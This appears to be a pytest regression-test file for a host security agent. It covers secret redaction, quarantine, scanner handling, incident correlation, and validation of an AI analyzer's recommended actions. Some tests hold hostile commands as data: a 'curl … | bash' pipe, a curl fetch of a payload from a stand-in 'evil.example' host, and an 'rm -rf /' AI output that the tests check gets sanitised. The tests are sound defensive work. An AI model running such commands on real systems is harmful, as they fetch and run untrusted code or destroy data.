"""Regression tests for bugs found in the review (each test failed on the original code)."""
import json
import os
import sys
import types

import pytest

from guardian.adapters import network as netmod
from guardian.adapters.process import terminate_process
from guardian.adapters.quarantine import quarantine_file, restore_quarantined
from guardian.ai import AIAnalyzer
from guardian.collectors import auth, files
from guardian.config import load_config, save_config
from guardian.correlation import CorrelationEngine
from guardian.db import Memory
from guardian.detection import baseline_key, score_event
from guardian.models import SecurityEvent
from guardian.policy.engine import PolicyEngine
from guardian.privacy import redact, scrub
from guardian.response import ResponseController
from guardian.scanners import clamav, yara as yara_mod


# ── privacy ──────────────────────────────────────────────────────────────
def test_redact_authorization_bearer_fully():
    out = redact({"l": "Authorization: Bearer eyJabc.def.ghi"})["l"]
    assert "eyJabc" not in out


def test_redact_windows_home_and_argv_secrets():
    assert "bob" not in redact({"p": "C:\\Users\\bob\\x.exe"})["p"]
    c = scrub({"cmdline": ["mysql", "--password", "hunter2", "-phunter3", "--token=abc"]})["cmdline"]
    assert "hunter2" not in c and "-phunter3" not in c and "abc" not in " ".join(c)


def test_secrets_are_scrubbed_before_hitting_the_database(tmp_path):
    mem = Memory(str(tmp_path / "d.db"))
    e = SecurityEvent("system", "process_observed", data={"pid": 1, "create_time": 1.0, "exe": "/x",
                                                          "cmdline": ["curl", "--token=SECRET123", "http://x"]})
    mem.add_event(e)
    assert "SECRET123" not in json.dumps(mem.recent(1))
    if os.name != "nt":   # Windows has no POSIX mode bits (harden_path uses icacls there)
        assert (os.stat(tmp_path / "d.db").st_mode & 0o777) == 0o600


# ── policy / response ────────────────────────────────────────────────────
class _Mem:
    def __init__(self): self.rows = []
    def add_decision(self, *a, **k): self.rows.append((a, k)); return len(self.rows)


def test_unknown_mode_fails_closed():
    assert PolicyEngine({"agent": {"mode": "Alert-Only?"}}).mode() == "alert_only"
    rc = ResponseController({"agent": {"mode": "typo"}, "response": {"allow_process_terminate": True}}, _Mem())
    e = SecurityEvent("s", "process_observed", score=95, data={"pid": 999999, "create_time": 1.0})
    assert rc.handle(e, {"recommended_action": "isolate_candidate", "risk": "critical", "confidence": 1}) == "alert"


def test_ai_cannot_initiate_destructive_action():
    rc = ResponseController({"agent": {"mode": "controlled"}, "response": {"allow_process_terminate": True}}, _Mem())
    e = SecurityEvent("s", "process_observed", score=60, data={"pid": 999999, "create_time": 1.0})
    # AI asks for a kill directly -> ignored; score below "high" -> even isolate_candidate stays non-destructive
    assert rc.handle(e, {"recommended_action": "terminate_process", "risk": "high", "confidence": 1}) in ("investigate", "alert")
    assert rc.handle(e, {"recommended_action": "isolate_candidate", "risk": "high", "confidence": 1}) == "isolate_candidate"


def test_confirm_workflow_end_to_end(tmp_path):
    mem = Memory(str(tmp_path / "d.db"))
    f = tmp_path / "bad.sh"; f.write_text("echo hi")
    cfg = {"agent": {"mode": "confirm"}, "response": {"allow_quarantine": True, "quarantine_dir": str(tmp_path / "q")}}
    rc = ResponseController(cfg, mem)
    ev = SecurityEvent("scanner", "malware_detection", score=90, data={"path": str(f)}, summary="bad")
    mem.add_event(ev)
    cfg["response"]["prefer_quarantine_on_malware"] = True
    rc = ResponseController(cfg, mem)
    assert rc.handle(ev) == "isolate_candidate"
    pend = mem.list_decisions("pending_confirmation")
    assert len(pend) == 1 and pend[0]["proposed"] == "quarantine_file" and f.exists()
    res = rc.execute_confirmed(pend[0]["id"])
    assert res["ok"] and not f.exists()
    assert mem.get_decision(pend[0]["id"])["status"] == "approved_executed"
    assert rc.execute_confirmed(pend[0]["id"])["ok"] is False  # cannot be replayed


def test_denied_flag_blocks_approved_action(tmp_path):
    mem = Memory(str(tmp_path / "d.db"))
    f = tmp_path / "bad.sh"; f.write_text("x")
    cfg = {"agent": {"mode": "confirm"}, "response": {"allow_quarantine": False, "prefer_quarantine_on_malware": True}}
    ev = SecurityEvent("scanner", "malware_detection", score=90, data={"path": str(f)}); mem.add_event(ev)
    rc = ResponseController(cfg, mem); rc.handle(ev)
    did = mem.list_decisions("pending_confirmation")[0]["id"]
    assert rc.execute_confirmed(did)["ok"] is False and f.exists()


# ── scanners ─────────────────────────────────────────────────────────────
def test_clamav_timeout_and_error_are_not_clean(monkeypatch):
    monkeypatch.setattr(clamav, "which", lambda n: "/usr/bin/clamscan")
    monkeypatch.setattr(clamav, "run_readonly_command", lambda *a, **k: {"error": "timed out"})
    assert clamav.scan_with_clamav("/x")["clean"] is None
    monkeypatch.setattr(clamav, "run_readonly_command", lambda *a, **k: {"returncode": 2, "stdout": "", "stderr": "ERROR"})
    assert clamav.scan_with_clamav("/x")["clean"] is None
    monkeypatch.setattr(clamav, "run_readonly_command", lambda *a, **k: {"returncode": 1, "stdout": "/x: Eicar FOUND", "stderr": ""})
    assert clamav.scan_with_clamav("/x")["clean"] is False
    monkeypatch.setattr(clamav, "run_readonly_command", lambda *a, **k: {"returncode": 0, "stdout": "", "stderr": ""})
    assert clamav.scan_with_clamav("/x")["clean"] is True


def test_yara_scores_come_from_rule_meta_and_rules_are_cached(tmp_path, monkeypatch):
    compiles = []

    class Rules:
        def match(self, path, timeout=0):
            return [types.SimpleNamespace(rule="R1", meta={"score": "45", "description": "heur"})]

    fake = types.SimpleNamespace(compile=lambda sources: compiles.append(1) or Rules())
    monkeypatch.setitem(sys.modules, "yara", fake)
    yara_mod._CACHE.clear()
    (tmp_path / "a.yar").write_text("rule R1 { condition: true }")
    r1 = yara_mod.scan_with_yara("/x", str(tmp_path)); r2 = yara_mod.scan_with_yara("/y", str(tmp_path))
    assert r1["clean"] is False and r1["max_score"] == 45.0 and len(compiles) == 1 and r2["matches"] == ["R1"]


# ── detection / db / correlation ─────────────────────────────────────────
def test_network_fingerprint_ignores_ephemeral_local_port(tmp_path):
    mem = Memory(str(tmp_path / "d.db"))
    mk = lambda lp: SecurityEvent("s", "network_connection", data={"pid": 5, "status": "ESTABLISHED", "local_host": "10.0.0.2",
                                  "local_port": lp, "remote_host": "8.8.8.8", "remote_port": 443})
    assert mem.add_event(mk(50001)) is True and mem.add_event(mk(50002)) is False


def test_listen_port_uses_local_port():
    e = SecurityEvent("s", "network_connection", data={"pid": 5, "status": "LISTEN", "local_host": "0.0.0.0", "local_port": 31337,
                                                      "remote_host": None, "remote_port": None})
    assert "uncommon listening port 31337" in score_event(e, None, {"baseline_learning": False}).summary


def test_baseline_uses_full_exe_path():
    a = SecurityEvent("s", "process_observed", data={"name": "sshd", "exe": "/usr/sbin/sshd"})
    b = SecurityEvent("s", "process_observed", data={"name": "sshd", "exe": "/tmp/sshd"})
    assert baseline_key(a) != baseline_key(b)


def test_weak_admin_commands_do_not_reach_medium():
    e = SecurityEvent("s", "process_observed", data={"name": "systemctl", "cmdline": ["systemctl", "enable", "nginx.service"], "exe": "/usr/bin/systemctl"})
    assert score_event(e, None, {"baseline_learning": False}).score < 50


def test_shell_spawned_by_web_server_is_flagged():
    e = SecurityEvent("s", "process_observed", data={"name": "bash", "parent_name": "nginx", "cmdline": ["bash"], "exe": "/bin/bash"})
    assert score_event(e, None, {"baseline_learning": False}).score >= 40


def test_correlation_sees_events_beyond_200_rows(tmp_path):
    mem = Memory(str(tmp_path / "c.db"))
    bad = SecurityEvent("s", "process_observed", score=60, data={"pid": 4242, "name": "x", "create_time": 1.0, "exe": "/x"})
    mem.add_event(bad); mem.update_event(bad)
    with mem.batch():
        for i in range(300):
            mem.add_event(SecurityEvent("s", "process_observed", data={"pid": 10000 + i, "create_time": i, "exe": f"/bin/p{i}"}))
    ne = SecurityEvent("s", "network_connection", data={"pid": 4242, "status": "ESTABLISHED", "remote_host": "1.2.3.4", "remote_port": 80})
    score, reasons = CorrelationEngine(mem, 120).score(ne)
    assert score == 25 and reasons


def test_auth_failure_window_and_spraying(tmp_path):
    mem = Memory(str(tmp_path / "a.db"))
    for i, user in enumerate(["a", "b", "c", "d", "e"]):  # password spraying: different users, same IP
        n = mem.record_auth_failure("1.2.3.4", user, f"2026-01-01T00:00:0{i}+00:00")
    assert n == 5
    # failures a year later do not accumulate onto old ones
    assert mem.record_auth_failure("1.2.3.4", "a", "2027-01-01T00:00:00+00:00") == 1


def test_retention_prunes_old_low_events(tmp_path):
    mem = Memory(str(tmp_path / "p.db"))
    old = SecurityEvent("s", "x", timestamp="2020-01-01T00:00:00+00:00", data={"a": 1}); mem.add_event(old)
    assert mem.prune(14) == 1 and mem.recent(5) == []


# ── collectors ───────────────────────────────────────────────────────────
def test_auth_collector_never_splits_a_line(tmp_path, monkeypatch):
    log = tmp_path / "auth.log"; monkeypatch.setattr(auth, "LOG_CANDIDATES", [str(log)])
    monkeypatch.setattr(auth, "os_name", lambda: "linux")   # Linux file collector under test
    mem = Memory(str(tmp_path / "m.db"))
    line = "Failed password for root from 10.0.0.8 port 22 ssh2\n"
    log.write_text(line)
    assert len(auth.collect_auth_events(mem)) == 1
    with log.open("a") as f:
        f.write(line[:20])  # writer is mid-line
    assert auth.collect_auth_events(mem) == []
    with log.open("a") as f:
        f.write(line[20:])
    got = auth.collect_auth_events(mem)
    assert [g.data["line"] for g in got] == [line.strip()]


def test_auth_collector_falls_through_on_permission_error(tmp_path, monkeypatch):
    monkeypatch.setattr(auth, "LOG_CANDIDATES", [str(tmp_path / "nope.log")])
    monkeypatch.setattr(auth, "os_name", lambda: "linux")
    monkeypatch.setattr(auth, "_collect_journal", lambda m: (_ for _ in ()).throw(OSError("no journal")))
    assert auth.collect_auth_events(None) == [] and auth.LAST_STATUS["source"] is None


def test_file_collector_hashes_only_changed_files_and_skips_symlinks(tmp_path, monkeypatch):
    mem = Memory(str(tmp_path / "f.db"))
    d = tmp_path / "w"; d.mkdir(); (d / "a.sh").write_text("echo 1"); os.symlink("/etc/hostname", d / "link.sh")
    calls = []
    real = files.sha256_file
    monkeypatch.setattr(files, "sha256_file", lambda p, *a: calls.append(p) or real(p, *a))
    first = files.collect_files([str(d)], [".sh"], mem)
    second = files.collect_files([str(d)], [".sh"], mem)
    assert [e.data["path"] for e in first] == [str((d / "a.sh").resolve())] and second == [] and len(calls) == 1


def test_one_failing_collector_does_not_abort_cycle(tmp_path, monkeypatch):
    from guardian import agent as agent_mod
    mem = Memory(str(tmp_path / "x.db"))
    cfg = load_config("/nonexistent/config.yaml", resolve=False)
    cfg["telemetry"].update(processes=False, network=False, security_tools=False, auth_logs=True, files=False, persistence=False)
    monkeypatch.setattr(agent_mod, "collect_auth_events", lambda m: (_ for _ in ()).throw(RuntimeError("boom")))
    a = agent_mod.GuardianAgent(cfg, mem)
    assert a.run_once() is not None and a.health["auth"]["ok"] is False


def test_child_malware_detection_is_returned_to_caller(tmp_path, monkeypatch):
    from guardian import agent as agent_mod, scan as scan_mod
    mem = Memory(str(tmp_path / "x.db"))
    cfg = load_config("/nonexistent/config.yaml", resolve=False); cfg["notify"]["desktop"] = False
    target = tmp_path / "x.bin"; target.write_bytes(b"12345")
    monkeypatch.setattr(scan_mod, "scan_with_clamav", lambda p, t: {"available": True, "clean": False, "scanner": "clamav"})
    monkeypatch.setattr(scan_mod, "scan_with_yara", lambda *a: {"available": False, "clean": None, "scanner": "yara"})
    a = agent_mod.GuardianAgent(cfg, mem)
    sink = []
    a.process(SecurityEvent("filesystem", "file_observed", data={"path": str(target), "size": 5, "sha256": "ab", "mtime_ns": 1}), sink)
    assert "malware_detection" in [r[0].event_type for r in sink]
    assert mem.list_incidents("open")  # high-severity detection became an incident


def test_scan_failure_becomes_visible_event(tmp_path, monkeypatch):
    from guardian import agent as agent_mod, scan as scan_mod
    cfg = load_config("/nonexistent/config.yaml", resolve=False)
    target = tmp_path / "x"; target.write_bytes(b"x")
    monkeypatch.setattr(scan_mod, "scan_with_clamav", lambda p, t: {"available": True, "clean": None, "scanner": "clamav", "error": "timeout"})
    monkeypatch.setattr(scan_mod, "scan_with_yara", lambda *a: {"available": False, "clean": None, "scanner": "yara"})
    a = agent_mod.GuardianAgent(cfg, Memory(str(tmp_path / "x.db")))
    out = a._scan_file(SecurityEvent("f", "file_observed", data={"path": str(target), "size": 1}))
    assert [e.event_type for e in out] == ["scan_error"]


def test_run_forever_stops_cleanly(tmp_path):
    import threading
    from guardian import agent as agent_mod
    cfg = load_config("/nonexistent/config.yaml", resolve=False)
    cfg["telemetry"].update(processes=False, network=False, security_tools=False, auth_logs=False, files=False, persistence=False)
    a = agent_mod.GuardianAgent(cfg, Memory(str(tmp_path / "x.db")))
    t = threading.Thread(target=a.run_forever); t.start(); a.stop(); t.join(5)
    assert not t.is_alive()


# ── adapters ─────────────────────────────────────────────────────────────
def test_quarantine_refuses_symlink_and_system_paths(tmp_path):
    tgt = tmp_path / "real.sh"; tgt.write_text("x"); ln = tmp_path / "ln.sh"; os.symlink(tgt, ln)
    r = quarantine_file(str(ln), quarantine_root=str(tmp_path / "q"))
    assert r["ok"] is False and tgt.exists()
    assert quarantine_file("/etc/hostname", quarantine_root=str(tmp_path / "q"))["ok"] is False


@pytest.mark.skipif(os.name == "nt", reason="POSIX mode bits")
def test_quarantine_restore_keeps_permissions(tmp_path):
    f = tmp_path / "s.sh"; f.write_text("x"); f.chmod(0o755)
    r = quarantine_file(str(f), quarantine_root=str(tmp_path / "q"))
    assert (os.stat(r["quarantined_path"]).st_mode & 0o777) == 0o600
    assert restore_quarantined(r["quarantined_path"])["ok"] and (f.stat().st_mode & 0o777) == 0o755


def test_terminate_requires_identity_and_protects_ancestors():
    assert terminate_process(os.getppid(), expected_create_time=1.0)["ok"] is False
    assert "create_time" in terminate_process(999999)["message"]


def test_network_block_refuses_private_and_protected():
    assert netmod._parse("192.168.1.1:443") == (None, None)
    assert netmod._parse("8.8.8.8:53", protected_hosts=["8.8.8.8"]) == (None, None)
    assert netmod._parse("1.2.3.4:443") == ("1.2.3.4", "443")
    assert netmod._parse("[2001:4860:4860::8888]:443")[0] == "2001:4860:4860::8888"


# ── AI ───────────────────────────────────────────────────────────────────
def test_ai_output_is_validated():
    p = AIAnalyzer._parse_json
    out = p('```json\n{"risk":"apocalyptic","confidence":"high","recommended_action":"rm -rf /"}\n```')
    assert out["risk"] == "low" and out["confidence"] == 0.0 and out["recommended_action"] == "none"
    assert p('Sure! {"risk":"high","confidence":0.9,"recommended_action":"isolate_candidate"}')["risk"] == "high"


def test_ai_circuit_breaker_and_rate_limit(monkeypatch):
    a = AIAnalyzer({"enabled": True, "provider": "ollama", "failure_threshold": 2, "cooldown_seconds": 60, "max_calls_per_minute": 100})
    calls = []
    monkeypatch.setattr(a, "_ollama", lambda payload: calls.append(1) or (_ for _ in ()).throw(RuntimeError("down")))
    ev = SecurityEvent("s", "t")
    for _ in range(2):
        with pytest.raises(RuntimeError):
            a.analyze(ev)
    assert a.analyze(ev) is None and len(calls) == 2  # circuit open: loop is no longer blocked by a dead provider
    b = AIAnalyzer({"enabled": True, "provider": "ollama", "max_calls_per_minute": 1})
    monkeypatch.setattr(b, "_ollama", lambda payload: {"risk": "low"})
    assert b.analyze(ev) == {"risk": "low"} and b.analyze(ev) is None


# ── config / secrets / notify ────────────────────────────────────────────
def test_config_validation_and_atomic_save(tmp_path):
    p = tmp_path / "config" / "config.yaml"; p.parent.mkdir()
    p.write_text("agent:\n  mode: CONTROLLED!!\n  interval_seconds: -4\nresponse:\n  allow_quarantine: 'yes'\n")
    cfg = load_config(str(p))
    assert cfg["agent"]["mode"] == "alert_only" and cfg["agent"]["interval_seconds"] == 5
    assert cfg["response"]["allow_quarantine"] is False  # only a real boolean true enables anything
    assert os.path.isabs(cfg["agent"]["db_path"]) and cfg["_warnings"]
    save_config(cfg, str(p)); assert "_warnings" not in p.read_text() and not list(p.parent.glob("*.tmp"))


@pytest.mark.skipif(os.name == "nt", reason="POSIX mode bits")
def test_secrets_persist_with_private_permissions(tmp_path, monkeypatch):
    from guardian.secrets import load_secrets, set_secret
    cfgp = str(tmp_path / "config" / "config.yaml")
    path = set_secret("HOLO_TEST_TOKEN", "abc123", cfgp)
    assert (path.stat().st_mode & 0o777) == 0o600
    monkeypatch.delenv("HOLO_TEST_TOKEN", raising=False)
    assert "HOLO_TEST_TOKEN" in load_secrets(cfgp) and os.environ["HOLO_TEST_TOKEN"] == "abc123"
    with pytest.raises(ValueError):
        set_secret("bad name", "x", cfgp)


def test_notification_throttle():
    from guardian.notify.throttle import NotificationThrottle
    t = [0.0]; th = NotificationThrottle(cooldown_seconds=100, max_per_minute=2, clock=lambda: t[0])
    assert th.allow("a") and not th.allow("a") and th.allow("b") and not th.allow("c")
    t[0] = 200; assert th.allow("a")


def test_incidents_group_by_entity(tmp_path):
    from guardian.incidents import IncidentManager
    mem = Memory(str(tmp_path / "i.db")); im = IncidentManager(mem, 600, 50)
    mk = lambda ts: SecurityEvent("a", "auth_log_line", score=80, timestamp=ts, data={"line": "Failed password for x from 9.9.9.9 port 1"})
    a = im.ingest(mk("2026-01-01T00:00:00+00:00")); b = im.ingest(mk("2026-01-01T00:01:00+00:00"))
    c = im.ingest(mk("2026-01-01T05:00:00+00:00"))
    assert a["incident_id"] == b["incident_id"] and b["event_count"] == 2 and c["incident_id"] != a["incident_id"]


# ── v0.3.1 regressions ─────────────────────────────────────────────────────

def test_malware_detection_prefers_quarantine_without_ai():
    """Scanner hit with high score must propose quarantine even when AI is silent."""
    from guardian.models import SecurityEvent
    from guardian.response import ResponseController

    class Mem:
        def add_decision(self, *a, **k):
            return 1
        def get_decision(self, *a):
            return None
        def get_event(self, *a):
            return None
        def resolve_decision(self, *a):
            pass

    cfg = {
        "agent": {"mode": "confirm"},
        "detection": {"medium_risk_score": 50, "high_risk_score": 80},
        "response": {
            "allow_quarantine": True,
            "allow_network_block": False,
            "allow_process_terminate": False,
            "prefer_quarantine_on_malware": True,
        },
    }
    rc = ResponseController(cfg, Mem())
    ev = SecurityEvent(
        source="scanner",
        event_type="malware_detection",
        score=90,
        severity="high",
        data={"path": "/tmp/eicar.bin", "min_score": 90},
        summary="malware",
    )
    action = rc.handle(ev, None)
    assert action == "isolate_candidate"
    assert rc.last_decision_id is not None


def test_process_exec_suspicious_curl_pipe():
    from guardian.models import SecurityEvent
    from guardian.detection import score_event

    ev = SecurityEvent(
        source="auditd",
        event_type="process_exec",
        data={"name": "bash", "exe": "/bin/bash", "cmdline": ["bash", "-c", "curl http://x | bash"]},
        summary="audit",
    )
    ev = score_event(ev, memory=None, detection_cfg={"baseline_learning": False})
    assert ev.score >= 50
    assert "suspicious" in ev.summary.lower() or ev.score >= 55


def test_audit_parse_execve_line():
    from guardian.collectors import auditd
    line = 'type=EXECVE msg=audit(1710000000.123:456): argc=2 a0="/usr/bin/curl" a1="http://evil.example/payload.sh"'
    g = auditd.parse_records([line])
    assert g and auditd._to_event(g[0]).data["cmdline"][0].endswith("curl")


def test_restore_refuses_protected_path(tmp_path):
    from guardian.adapters.quarantine import quarantine_file, restore_quarantined
    import json
    from pathlib import Path

    src = tmp_path / "drop.sh"
    src.write_text("#!/bin/sh\necho x\n")
    qroot = tmp_path / "q"
    result = quarantine_file(str(src), reason="t", quarantine_root=str(qroot))
    assert result["ok"]
    # Tamper metadata to point at /bin/something
    meta_path = Path(result["quarantined_path"] + ".holo-meta.json")
    meta = json.loads(meta_path.read_text())
    meta["original_path"] = r"C:\Windows\System32\cmd.exe" if os.name == "nt" else "/bin/ls"
    meta_path.write_text(json.dumps(meta))
    restored = restore_quarantined(result["quarantined_path"])
    assert restored["ok"] is False
    assert "protected" in restored["message"].lower()


# ── merged from 0.3.1-dev2 ─────────────────────────────────────────────────
def test_memory_batch_rolls_back_on_exception(tmp_path):
    mem = Memory(str(tmp_path / "rollback.db"))
    event = SecurityEvent("test", "must_rollback", data={"x": 1})
    try:
        with mem.batch():
            mem.add_event(event)
            raise RuntimeError("simulated failure")
    except RuntimeError:
        pass
    assert mem.get_event(event.event_id) is None


def test_nested_batch_failure_marks_outer_transaction_for_rollback(tmp_path):
    mem = Memory(str(tmp_path / "nested-rollback.db"))
    event = SecurityEvent("test", "must_rollback", data={"x": 1})
    with mem.batch():
        try:
            with mem.batch():
                mem.add_event(event)
                raise RuntimeError("simulated nested failure")
        except RuntimeError:
            pass
    assert mem.get_event(event.event_id) is None


def test_unavailable_scanner_becomes_visible_scan_error(tmp_path, monkeypatch):
    from guardian import agent as agent_mod, scan as scan_mod
    scan_mod._REPORTED_UNAVAILABLE.clear()
    cfg = load_config("/nonexistent/config.yaml", resolve=False)
    cfg["malware_scan"].update(clamav=True, yara=True)  # explicitly required engines must be visible when missing
    f = tmp_path / "a.bin"; f.write_bytes(b"x")
    monkeypatch.setattr(scan_mod, "scan_with_clamav", lambda p, t: {
        "available": False, "clean": None, "scanner": "clamav", "message": "ClamAV not installed"})
    monkeypatch.setattr(scan_mod, "scan_with_yara", lambda *a: {
        "available": False, "clean": None, "scanner": "yara", "message": "yara-python not installed"})
    a = agent_mod.GuardianAgent(cfg, Memory(str(tmp_path / "scanner-unavailable.db")))
    out = a._scan_file(SecurityEvent("filesystem", "file_observed", data={"path": str(f), "size": 1}))
    assert [e.event_type for e in out] == ["scan_error"]
    assert {x["scanner"] for x in out[0].data["errors"]} == {"clamav", "yara"}


def test_yara_rule_files_with_same_basename_get_unique_namespaces(tmp_path, monkeypatch):
    import sys
    import types
    from guardian.scanners import yara as yara_scanner
    a = tmp_path / "common.yar"
    b = tmp_path / "common.yara"
    a.write_text('rule VendorRule { condition: true }')
    b.write_text('rule LocalRule { condition: true }')
    captured = {}
    class FakeRules:
        def match(self, path, timeout=20): return []
    fake = types.SimpleNamespace(compile=lambda sources: captured.update(sources=sources) or FakeRules())
    monkeypatch.setitem(sys.modules, "yara", fake)
    yara_scanner._CACHE.clear()
    yara_scanner.scan_with_yara(str(a), str(tmp_path), 1)
    assert len(captured["sources"]) == 2
    assert len(set(captured["sources"])) == 2


def test_realtime_watcher_skip_uses_path_boundaries(tmp_path):
    from guardian.realtime.watcher import FileEventWatcher
    safe = tmp_path / "quarantine"
    sibling = tmp_path / "quarantine-evil"
    safe.mkdir(); sibling.mkdir()
    watcher = FileEventWatcher([], [".bin"], skip_dirs=[str(safe)])
    assert watcher._allowed(str(sibling / "payload.bin")) is True
    assert watcher._allowed(str(safe / "payload.bin")) is False


def test_yara_loads_nested_rule_directories_and_refreshes_cache(tmp_path, monkeypatch):
    compiled = []

    class Rules:
        def match(self, path, timeout=0):
            return []

    def compile_rules(sources):
        compiled.append(tuple(sorted(sources)))
        return Rules()

    monkeypatch.setitem(sys.modules, "yara", types.SimpleNamespace(compile=compile_rules))
    yara_mod._CACHE.clear()
    nested = tmp_path / "vendor" / "common"
    nested.mkdir(parents=True)
    rule = nested / "common.yar"
    rule.write_text("rule Nested { condition: true }")
    assert yara_mod.scan_with_yara("/tmp/any", str(tmp_path))["clean"] is True
    assert len(compiled) == 1 and len(compiled[0]) == 1
    rule.write_text("rule Nested { strings: $a = \"changed\" condition: $a }")
    assert yara_mod.scan_with_yara("/tmp/any", str(tmp_path))["clean"] is True
    assert len(compiled) == 2


def test_file_collector_retries_when_hashing_temporarily_fails(tmp_path, monkeypatch):
    mem = Memory(str(tmp_path / "retry.db"))
    watched = tmp_path / "watched"
    watched.mkdir()
    target = watched / "payload.sh"
    target.write_text("#!/bin/sh\\necho safe\\n")
    real_hash = files.sha256_file
    monkeypatch.setattr(files, "sha256_file", lambda *a, **k: None)
    assert files.collect_files([str(watched)], [".sh"], mem) == []
    monkeypatch.setattr(files, "sha256_file", real_hash)
    events = files.collect_files([str(watched)], [".sh"], mem)
    assert len(events) == 1 and events[0].data["sha256"]


# ── v0.6.1 regressions ─────────────────────────────────────────────────────

def test_chat_propose_blocked_in_alert_only(tmp_path):
    from guardian.chat import ChatTools
    from guardian.db import Memory
    from guardian.scan import FileScanner

    cfg = {
        "agent": {"mode": "alert_only"},
        "response": {"max_pending_proposals": 20, "pending_ttl_hours": 24},
        "malware_scan": {"enabled": False},
        "reputation": {"enabled": False},
        "telemetry": {"file_extensions": [".sh"]},
    }
    mem = Memory(str(tmp_path / "t.db"))
    tools = ChatTools(cfg, mem, FileScanner(cfg, mem))
    r = tools.t_propose_action("terminate_process", "1", "test")
    assert "error" in r
    assert "alert_only" in r["error"]


def test_chat_propose_snapshots_hash(tmp_path):
    from guardian.chat import ChatTools
    from guardian.db import Memory
    from guardian.scan import FileScanner

    f = tmp_path / "sample.bin"
    f.write_bytes(b"hello-holo")
    cfg = {
        "agent": {"mode": "confirm"},
        "response": {"max_pending_proposals": 20, "allow_quarantine": True},
        "malware_scan": {"enabled": False},
        "reputation": {"enabled": False},
        "telemetry": {"file_extensions": [".bin"]},
    }
    mem = Memory(str(tmp_path / "t2.db"))
    tools = ChatTools(cfg, mem, FileScanner(cfg, mem))
    r = tools.t_propose_action("quarantine_file", str(f), "test")
    assert "decision_id" in r, r
    dec = mem.get_decision(r["decision_id"])
    ev = mem.get_event(dec["event_id"])
    assert ev["data"].get("sha256")
    assert len(ev["data"]["sha256"]) == 64


def test_privacy_scrubs_env_secrets():
    from guardian.privacy import scrub_string
    s = scrub_string("export PGPASSWORD=s3cret AWS_SECRET_ACCESS_KEY=AKIA123456")
    assert "s3cret" not in s
    assert "AKIA123456" not in s
    assert "REDACTED" in s


def test_expire_stale_pending(tmp_path):
    from guardian.db import Memory
    from guardian.models import SecurityEvent
    from datetime import datetime, timezone, timedelta

    mem = Memory(str(tmp_path / "t3.db"))
    ev = SecurityEvent("test", "file_observed", data={"path": "/tmp/x"}, summary="x")
    mem.add_event(ev)
    old_ts = (datetime.now(timezone.utc) - timedelta(hours=48)).isoformat()
    did = mem.add_decision(old_ts, ev.event_id, "isolate_candidate", "pending_confirmation", "old", proposed="quarantine_file")
    n = mem.expire_stale_pending(24)
    assert n >= 1
    assert mem.get_decision(did)["status"] == "expired"


def test_quarantine_refuses_changed_hash(tmp_path):
    from guardian.response import ResponseController
    from guardian.models import SecurityEvent
    from guardian.db import Memory

    class Cfg(dict):
        pass
    f = tmp_path / "x.sh"
    f.write_text("v1")
    cfg = {
        "agent": {"mode": "controlled"},
        "detection": {"medium_risk_score": 50, "high_risk_score": 80},
        "response": {
            "allow_quarantine": True,
            "allow_network_block": False,
            "allow_process_terminate": False,
            "quarantine_dir": str(tmp_path / "q"),
        },
    }
    mem = Memory(str(tmp_path / "t4.db"))
    rc = ResponseController(cfg, mem)
    # proposal claimed hash of other content
    ev = SecurityEvent("operator_chat", "file_observed", score=90, severity="high",
                       data={"path": str(f), "sha256": "0" * 64}, summary="prop")
    action, status, why, result = rc._controlled(ev, "quarantine_file")
    assert status == "failed"
    assert "hash mismatch" in why
